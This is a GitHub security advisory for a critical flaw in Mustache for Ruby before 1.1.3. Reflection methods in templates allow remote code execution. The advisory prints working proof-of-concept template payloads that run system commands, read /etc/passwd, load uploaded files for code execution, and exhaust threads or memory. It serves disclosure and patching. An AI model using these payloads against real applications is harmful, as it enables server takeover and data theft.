---
id: "ghsa-5hrj-7fc3-cmx9"
title: "GHSA-5hrj-7fc3-cmx9: Mustache for Ruby: RCE using built-in method access"
aliases:
  - "GHSA-5hrj-7fc3-cmx9"
  - "CVE-2026-130001"
order: 79738881
ghsa:
  id: "GHSA-5hrj-7fc3-cmx9"
  severity: "CRITICAL"
  published: "2026-11-18T16:28:29Z"
  modified: "2026-12-07T18:14:11Z"
  ecosystems:
    - "RubyGems"
  packages:
    - "mustache"
  cwes:
    - "CWE-470"
    - "CWE-913"
---

# GHSA-5hrj-7fc3-cmx9: Mustache for Ruby: RCE using built-in method access

| Field | Value |
| --- | --- |
| Advisory | GHSA-5hrj-7fc3-cmx9 |
| Aliases | CVE-2026-130001 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-470](https://cwe.mitre.org/data/definitions/470.html), [CWE-913](https://cwe.mitre.org/data/definitions/913.html) |
| Published | 2026-11-18T16:28:29Z |
| Modified | 2026-12-07T18:14:11Z |
| Reviewed by GitHub | 2026-11-18T16:28:29Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| RubyGems | mustache | introduced 0, fixed 1.1.3 | \<= 1.1.2 |

## Details

#### Summary

Mustache for Ruby prior to version **1.1.3** allowed access to reflection/metaprogramming methods.
An attacker controlling the template string can achieve arbitrary code execution without any additional requirements.

#### Details
Mustache is often suggested as a safe simple template language to avoid SSTI vulnerabilities.[^1] [^2]

Mustache for Ruby prior to version **1.1.3** did not properly restrict access to reflection/metaprogramming methods which could be used to access objects and functions not directly passed to the template engine.

Using `class`, `superclass` and `subclasses` allows combining multiple built-in functions to demonstrate RCE on Ruby 3.3+ without external dependencies or configuration requirements.

Additional methods provided by the application or installed gems can further expand the attack surface but exploitation was proven without them.

#### PoC
All discovered payloads were tested using `ruby -e` shell commands with `mustache` as the only explicitly required gem:

```bash
ruby -e 'require "mustache"; puts Mustache.render("PAYLOAD GOES HERE")'
```

This template allows arbitrary code execution on Ruby 3.3+:

```mustache
{{#class.class.superclass.superclass.superclass}}
    {{#subclasses}}
        {{#subclasses}}
            {{#pipe.rotate.first}}
                {{#syswrite}}
                    system("sleep 5")
                    puts 1337*1337
                {{/syswrite}}
                fd={{fileno}}
                {{close}}
            {{/pipe.rotate.first}}
        {{/subclasses}}
    {{/subclasses}}
{{/class.class.superclass.superclass.superclass}}
{{#class.class.superclass.superclass.superclass}}
    {{#subclasses}}
        {{#subclasses}}
            {{#from_path}}/proc/self/fd/15{{/from_path}}
        {{/subclasses}}
    {{/subclasses}}
{{/class.class.superclass.superclass.superclass}}
```

This template allows error-based file read or file upload to RCE escalation on Ruby 3.3+:

```mustache
{{#class.class.superclass.superclass}}
    {{#subclasses}}
        {{#from_path}}/etc/passwd{{/from_path}}
    {{/subclasses}}
{{/class.class.superclass.superclass}}
```

This template allows access to the `require` function which can also be used as a file upload to RCE escalation:

```mustache
{{#class.class.superclass.superclass}}
	{{#included_modules}}
		{{#require}}../uploads/payload.rb{{/require}}
	{{/included_modules}}
{{/class.class.superclass.superclass}}
```

This template can be used as a file upload to RCE escalation:

```mustache
{{#class.class.superclass.superclass}}
	{{#subclasses}}
		{{#subclasses}}
			{{#load}}../uploads/payload.png{{/load}}
		{{/subclasses}}
	{{/subclasses}}
{{/class.class.superclass.superclass}}
```

This template causes the thread to sleep forever:

```mustache
{{#class.class.superclass.superclass}}
    {{#included_modules}}
        {{#sleep}}{{/sleep}}
    {{/included_modules}}
{{/class.class.superclass.superclass}}
```

This template causes infinite memory consumption:

```mustache
{{#class.class.superclass.superclass}}
    {{#subclasses}}
        {{#subclasses}}
            {{#cycle}}test{{/cycle}}
        {{/subclasses}}
    {{/subclasses}}
{{/class.class.superclass.superclass}}
```

Universal RCE payloads for other Ruby versions and other payloads could exist, as the attack surface is very large.
The presented list only contains payloads discovered using a fairly primitive approach.

> [!CAUTION]
> Exploitation is not limited to the discovered Exploits/PoCs and real-life web applications are likely to expose even more dangerous functionality.

#### Impact
An attacker with the ability to modify the template string can execute arbitrary code in the context of the Ruby application.

#### Rationale for CVSS assessment:

- Attack Vector: Network
> No network requirements are present for exploitation.
> Templating functionality is often provided on public websites.
- Attack Complexity: Low
> Attacker can expect reliable and repeatable exploitation.
> There are no requirements beyond attacker's control.
- Privileges Required: None
> Mustache is often used for untrusted user-supplied templates.
> Exploitation is often possible without authorization or by using self-registered accounts (without prior privileges).
> Mustache by itself does not provide access control functionality.
- User Interaction: None
> Exploitation does not require any user interaction to achieve RCE.
- Scope: Unchanged
> The code is executed with the same privileges as the web application, without changing the scope.
- Confidentiality Impact: High
> Arbitrary code execution leads to the total loss of confidentiality.
- Integrity Impact: High
> Arbitrary code execution leads to the total loss of integrity.
- Availability Impact: High
> Arbitrary code execution can be used to achieve the total loss of availability.

#### References
[^1]: https://portswigger.net/knowledgebase/papers/serversidetemplateinjection.pdf
[^2]: https://hackerone.com/reports/423541

## References

- WEB: <https://github.com/mustache/mustache/security/advisories/GHSA-5hrj-7fc3-cmx9>
- WEB: <https://github.com/mustache/mustache/commit/2bf0a2c2432c3bf19eab94e836d0673a56af3967>
- WEB: <https://github.com/mustache/mustache/commit/6f0b0a27a86499fee79b7f9973439efc0a49b56d>
- WEB: <https://github.com/mustache/mustache/commit/b015f866942a6eb45ce4d34009f2ba6ff16ce4c1>
- WEB: <https://github.com/mustache/mustache/commit/bb646c7a5d64bfc3eb73382ef0eb8e145bbb1e52>
- WEB: <https://hackerone.com/reports/423541>
- PACKAGE: <https://github.com/mustache/mustache>
- WEB: <https://github.com/rubysec/ruby-advisory-db/blob/master/gems/mustache/CVE-2026-130001.yml>
- WEB: <https://portswigger.net/knowledgebase/papers/serversidetemplateinjection.pdf>
- WEB: <https://www.cve.org/CVERecord?id=CVE-2026-130001>
